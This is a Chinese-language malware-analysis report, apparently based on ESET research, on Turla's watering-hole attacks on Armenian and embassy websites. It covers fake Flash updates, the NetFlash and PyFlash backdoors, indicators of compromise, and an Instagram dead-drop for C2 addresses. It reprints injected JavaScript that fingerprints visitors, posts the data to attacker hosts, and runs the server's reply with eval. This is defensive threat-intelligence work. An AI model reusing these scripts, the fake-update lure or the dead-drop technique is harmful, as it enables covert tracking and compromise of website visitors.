# [APT] Turla水坑劫持政务网站弹出伪造Flash更新提示框诱导安装木马

* **攻击类型**：高危权限诱导 · 水坑攻击（Watering Hole / Strategic Web Compromise）× 访客指纹精准筛选 × 伪造 Adobe Flash 更新弹窗 / 恶意 Firefox 浏览器扩展社交工程诱骗
* **活跃时间与地区**：2017 年（Firefox 扩展水坑分支，滥用 Instagram 评论死信箱）及 2019 年初 – 2019 年 11 月末（亚美尼亚政务网站水坑行动，ESET 于 2020 年 3 月披露） · 亚美尼亚政府与外交机构（含驻俄罗斯领事部门、纳卡自然保护部门、国际安全研究所及存款保障基金等至少 4 个网站），以及早先（2017 年披露）全球多国驻美使领馆与政府部门（纳米比亚、赞比亚、俄罗斯、印尼、伊拉克驻美使馆，非洲联盟，吉尔吉斯斯坦/乌兹别克斯坦/摩尔多瓦外交部等至少 19 个被入侵站点） · 仅对目标 IP 段或“感兴趣”的极少数高价值访客精准投毒（例如 2017 年 2 月 Instagram 隐藏链接仅记录到 17 次点击）。
* **涉事软件与样本**：
  * **伪装载体与诱骗载荷**：伪造的 Adobe Flash 更新安装程序（与正版 Adobe Flash v14 或 Adobe Flash v32 `%TEMP%\adobe.exe` 捆绑）、冒牌瑞士安全公司网站诱导安装的恶意 Firefox 扩展 `html5.xpi`
  * **恶意家族**：`Skipper`（第一阶段后门，含 RAR-SFX 双层压缩与通信 DLL）、`NetFlash`（.NET 下载器，落地为 `%TEMP%\winhost.exe`，ESET 检出名 `MSIL/Turla.D` / `MSIL/Turla.F`）、`PyFlash`（Python `py2exe` 编译打包的第二阶段后门，ESET 检出名 `Win32/Turla.EM`）、恶意 Firefox JavaScript 扩展后门（`html5.xpi`）
  * **样本哈希（SHA-1）**：
    * `973620A7AB28A2CBA82DC2A613CD24ED43734381`（NetFlash Dropper，编译时间 `2019-08-29 04:14:46 UTC`，`MSIL/Turla.D`）
    * `B6567F988C9ACC5DF3CBD72409FC70D54EA412BB`（NetFlash，编译时间 `2019-09-03 11:12:04 UTC`，`MSIL/Turla.D`）
    * `9F81710B85AA7088505C1EECCE9DA94A39A2DC06`（NetFlash，编译时间 `2019-08-29 04:12:33 UTC`，`MSIL/Turla.F`）
    * `32430B11E42EDEB63A11E721927FFBABE7C9CFEA`（PyFlash，`Win32/Turla.EM`）
    * `620A669EC0451C9F079FB4731F254AC577902E5E`（Skipper communication DLL，编译时间 `2018-08-29 09:43:18 UTC`，`Win32/Turla.EJ`）
    * `5ba7532b4c89cc3f7ffe15b6c0e5df82a34c22ea`（`html5.xpi` 恶意 Firefox 扩展）
    * `8e6c9e4582d18dd75162bcbc63e933db344c5680`（`html5.xpi` 恶意 Firefox 扩展）
  * **被入侵政务/外交水坑站点（2019–2020 亚美尼亚行动）**：`armconsul[.]ru`（亚美尼亚驻俄使馆领事部）、`mnp.nkr[.]am`（自然保护与自然资源部）、`aiisa[.]am`（亚美尼亚国际与安全事务研究所）、`adgf[.]am`（亚美尼亚存款保障基金）
  * **C2 与远程脚本基础设施**：`skategirlchina[.]com/wp-includes/data_from_db_top.php`、`skategirlchina[.]com/wp-includes/ms-locale.php`、`37.59.60[.]199/2018/.config/adobe`、`134.209.222[.]206:15363`（NetFlash 硬编码 C2）、`85.222.235[.]156:8000`（PyFlash HTTP C2）；2017 年分支：`mentalhealthcheck[.]net/update/counter.js`、`mentalhealthcheck[.]net/script/pde.js`、`static.travelclothes[.]org/dolR_1ert.php`（经 Britney Spears 官方 Instagram 帖子 `BO8gU41A45g` 评论区零宽字符隐藏的 `bit.ly/2kdhuHX` 跳转解析）
  * **涉事高危权限 / 机制**：Windows 计划任务持久化（每 5 分钟执行一次）、AES-128-CBC 加密 HTTP 通信、`subprocess32.Popen` 任意命令执行；Firefox 传统扩展 `XPCOM` 磁盘写权限与 `sdk/system/child_process` 进程启动权限。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：侵入政务与外交官网植入水坑脚本及访客指纹筛选

* **行为序列与强迫交互**：
  1. 国家级间谍组织 Turla 通过未知方式攻陷高价值目标日常访问的政务、外交及研究机构官网（如自 2019 年初起入侵至少 4 家亚美尼亚核心网站：`armconsul[.]ru`、`mnp.nkr[.]am`、`aiisa[.]am`、`adgf[.]am`；2017 年则入侵至少 19 家多国驻美使领馆与外交部官网）。
  2. 攻击者在网站现有的合法 JavaScript 库末尾（如 `mnp.nkr[.]am` 的 `jquery-migrate.min.js`、`armconsul[.]ru` 的 `bundle.0eb0f2cb2808b4b35a94.js`、`aiisa[.]am` 的 `js_rA9bo8_O3Pnw_5wJXExNhtkUMdfBYCifTJctEJ8C_Mg.js`）追加高度混淆的恶意 JS 片段（2017 年版本甚至在注释中伪造 `<!-- Clicky Web Analytics (start) -->` 统计代码名目以迷惑巡检人员）。
  3. 访客浏览器加载网页后，自动从远程水坑服务器（`skategirlchina[.]com/wp-includes/data_from_db_top.php` 或早先的 `mentalhealthcheck[.]net/update/counter.js`）拉取第二阶段脚本。该脚本优先依据 IP 段或设备画像筛选“感兴趣”的目标（非目标访客仅收到无害的 MD5 哈希脚本）。
  4. 对选中的目标访客，脚本在浏览器内植入持久化的 `evercookie`（跨本地数据库、Flash 本地共享对象、Silverlight 存储等多重位置写入随机 MD5 标识，即使用户清空普通 Cookie 仍能跨站追踪回访），同时采集屏幕分辨率、色彩深度、操作系统版本、时区及浏览器插件列表（早先版本调用 `PluginDetect` 检测 Java/Flash/Shockwave/AdobeReader 版本）并通过 `POST` 发回 C2 服务器；服务端返回的响应代码直接通过 `eval(m)` 在客户端执行。
* **真实诱骗原话 / 界面文案**：

> **【被入侵网页源码中的伪装分析脚本注释（2017 分支）】**
> * `"<!-- Clicky Web Analytics (start) -->"`（冒用实时网页分析框架 Clicky 名称以在非专业人工审计中伪装成合法流量统计代码）

![阶段 1 实景（报告原图）：注入亚美尼亚政务网站 mnp.nkr[.]am 的 jquery-migrate.min.js 末尾的混淆水坑脚本](../../assets/report_screenshots/p1_perm/www-eset-com-5ab270598d_9b1c7e21.png)

#### 阶段 2：向特定高价值访客弹出伪造 Adobe Flash 更新 / 扩展安装框

* **行为序列与强迫交互**：
  1. 整个攻击过程**未使用任何浏览器漏洞（zero-day 或 N-day 浏览器溢出）**，完全依赖社会工程学界面诱骗。当服务端判定当前政务/外交访客符合筛选条件时，向浏览器下发一段动态创建 `iframe` 的 JavaScript。
  2. 该 `iframe` 在受害者正在浏览的权威政务官网页面上方渲染出一个高仿真的 **Adobe Flash 更新警告提示框**（而在 2017 年分支中，则是通过伪造的瑞士安全公司网站页面要求毫无戒心的访客安装所谓的 HTML5 相关 Firefox 扩展 `html5.xpi`）。
  3. 只有极少数被 Turla 操作员标记为高价值的目标才会触发该诱骗弹窗。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 当访客被服务端判定为目标对象时，水坑返回的脚本创建 `iframe` 并向用户展示一个伪造的 Adobe Flash 更新警告弹窗，以此诱骗用户点击下载恶意 Flash 安装程序（在 2017 年分支中，则由伪造的瑞士安全公司网页直接向访客发出安装恶意 Firefox 扩展 `html5.xpi` 的请求）。

#### 阶段 3：诱导手动下载并运行“正版捆绑”恶意安装包

* **行为序列与强迫交互**：
  1. 受害者轻信政府官网上弹出的 Flash 过期/更新警告，点击确认后从与 `iframe` 同源的服务器（`skategirlchina[.]com`）手动下载恶意可执行文件。
  2. 受害者手动双击运行该安装程序。为了彻底打消受害者的怀疑，安装程序在后台释放木马的同时，会同步弹出并执行**真正的 Adobe Flash 官方安装程序**（2019 年 9 月前为 RAR-SFX 自解压包内嵌正版 Adobe Flash v14 安装器，2019 年 9 月起改为 .NET 释放器释放正版 Adobe Flash v32 至 `%TEMP%\adobe.exe`），使受害者亲眼看到 Flash 正常完成升级，误以为警告提示完全真实可信。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：分级持久化驻留、加密间谍窃密与自毁响应

* **行为序列与强迫交互**：
  1. **早期载荷链（2019 年 9 月前：`Skipper`）**：第一层 RAR-SFX 解压并运行正版 Flash v14 及第二层 RAR-SFX，部署 Turla 经典的 `Skipper` 第一阶段后门，其通信模块回连同一水坑 C2 服务器 `skategirlchina[.]com/wp-includes/ms-locale.php`。
  2. **新载荷链（2019 年 9 月起：`NetFlash` + `PyFlash`）**：恶意 .NET 安装器同时在 `%TEMP%\adobe.exe` 释放 Flash v32 并在 `%TEMP%\winhost.exe` 释放 `.NET` 下载器 `NetFlash`。`NetFlash` 从硬编码 URL（如 `134.209.222[.]206:15363`）拉取第二阶段后门 `PyFlash`（由 `py2exe` 打包的独立 Python 可执行文件），并创建 **Windows 计划任务**实现每 5 分钟（默认间隔，可动态修改）自动拉起持久化。
  3. **信息搜集与远程控制（`PyFlash`）**：`PyFlash` 首次运行即自动执行 `systeminfo`、`tasklist`、`ipconfig /all`、`getmac`、`arp -a` 采集主机软硬件与内网拓扑信息，并使用硬编码密钥和 IV 通过 AES-128-CBC 加密后经 HTTP POST 回传至 C2（如 `85.222.235[.]156:8000`）。
  4. **JSON 指令执行与自毁清理**：C2 下发 JSON 格式指令控制 `PyFlash` 执行四类操作：从 HTTP(S) 下载附加文件、通过 `subprocess32.Popen` 执行任意 Windows 命令、调整计划任务轮询间隔，以及“杀死/卸载（Kill）”自身。执行卸载指令时，木马会向 C2 回传一条带有黑色幽默色彩的确认 POST 字符串。
  5. **Firefox 扩展分支（`html5.xpi`）**：早期被诱导安装的扩展利用 `XPCOM` 写盘与 `sdk/system/child_process` 拉起进程，先以 AES 加密回传系统信息，再通过读取 Britney Spears 官方 Instagram 帖子下的特定评论（经自定义哈希校验 `183` 与零宽连接符 `\u200d` 正则提取 `bit.ly/2kdhuHX`）动态获取 C2 地址并执行任意文件执行、目录枚举与文件上下传。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段对受害者的诱骗话术（仅 `PyFlash` 卸载确认回传内部报文为 `"I'm dying :( Tell my wife that i love her..."`）。

---

### 真实样本静态逆向与代码对抗特征

* **水坑访客指纹筛选与 `evercookie` 脚本核心逻辑（`skategirlchina[.]com` 投递）**：
  ```javascript
  function f_ec(){
      var ec = new evercookie({domain:'http://skategirlchina[.]com/wp-includes/data_from_db_top.php',baseurl:'?http://skategirlchina[.]com/wp-includes/data_from_db_top.php'});
      ec.get("ec", function(value) {
          if (value!=undefined){
              var jsonText = {'ec': ''+value+'',
                              'scp':screen.pixelDepth==undefined?''+0+'':''+screen.pixelDepth+'',
                              'scw':''+screen.width+'',
                              'sch':''+screen.height+'',
                              'bn':''+bn+'', 'bv':''+bv+'', 'bc':''+bc+'',
                              'osn':''+osn+'', 'osv':''+osv+'', 'osc':''+osc+'',
                              'adr':''+adr+'', 'pdr':''+pdr+'',
                              'fla':''+fla+'', 'jav':''+jav+'', 'wmp':''+wmp+'',
                              'msw':''+msw+'', 'qui':''+qui+'', 'sho':''+sho+'',
                              'type':'info',
                              'tiz': ''+(new Date().getTimezoneOffset()/60)+''
                              };
              var json = JSON.stringify(jsonText);
              ajax({
                  content_type : 'application/json',
                  url:  'http://skategirlchina[.]com/wp-includes/data_from_db_top.php?http://skategirlchina[.]com/wp-includes/data_from_db_top.php',
                  crossDomain: true,
                  type: 'POST',
                  data: json,
                  onSuccess: function(m){
                      eval(m);
                  }
              });
          }
          else{
             ec.set('ec', '<redacted MD5 value>');
             setTimeout(f_ec,1500);
          }
      });
  }
  ```

* **2017 水坑脚本注入与 `PluginDetect` 探测片段（`mentalhealthcheck[.]net`）**：
  ```javascript
  function cb_custom() {
      loadScript("http://www.mentalhealthcheck.net/script/pde.js", cb_custom1);
  }
  function cb_custom1() {
      PluginDetect.getVersion('.');
      myResults['Java']=PluginDetect.getVersion('Java');
      myResults['Flash']=PluginDetect.getVersion('Flash');
      myResults['Shockwave']=PluginDetect.getVersion('Shockwave');
      myResults['AdobeReader']=PluginDetect.getVersion('AdobeReader') || PluginDetect.getVersion('PDFReader');
      var ec = new evercookie();
      ec.get('thread', getCookie)
  ```

* **Instagram 零宽连接符隐蔽死信箱（`html5.xpi` 扩展）**：
  * 扩展遍历 `https://www.instagram.com/p/BO8gU41A45g/` 下评论，对评论计算自定义哈希，若等于 `183`，则运行正则 `(?:\\u200d(?:#|@)(\\w)` 提取紧随零宽连接符 `\u200d`（Zero Width Joiner）与 `#`/`@` 后的字符。
  * 命中的 2017 年 2 月 6 日评论原文：`smith2155<200d>#2hot ma<200d>ke lovei<200d>d to <200d>her, <200d>uupss <200d>#Hot <200d>#X`，提取拼接后还原为 `http://bit.ly/2kdhuHX`，最终重定向至 C2 `static.travelclothes.org/dolR_1ert.php`。
  * 注意 ESET 指出 Firefox 57 起全面转向 WebExtensions 并移除 `XPCOM` 与 `sdk/system/child_process` API，导致该代扩展失效。

* **`NetFlash` 与 `PyFlash` 关键对抗参数**：
  * 释放路径：`%TEMP%\adobe.exe`（正版 Adobe Flash v32 掩护程序）、`%TEMP%\winhost.exe`（`NetFlash` 下载器）。
  * 加密与通信：`PyFlash` 采用 `AES-128-CBC` 加密全部 HTTP C2 报文；支持基于 `subprocess32.Popen` 的命令执行、计划任务周期修改、文件下载以及自毁卸载确认报文（`"I'm dying :( Tell my wife that i love her..."`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ESET WeLiveSecurity: Tracking Turla: New backdoor delivered via Armenian watering holes](https://www.eset.com/blog/en/research/tracking-turla-new-backdoor-armenian-watering-holes)
  * [ESET: Turla's watering hole campaign: An updated Firefox extension](https://www.eset.com/blog/en/research/turlas-watering-hole-campaign-updated-firefox-extension-abusing-instagram)
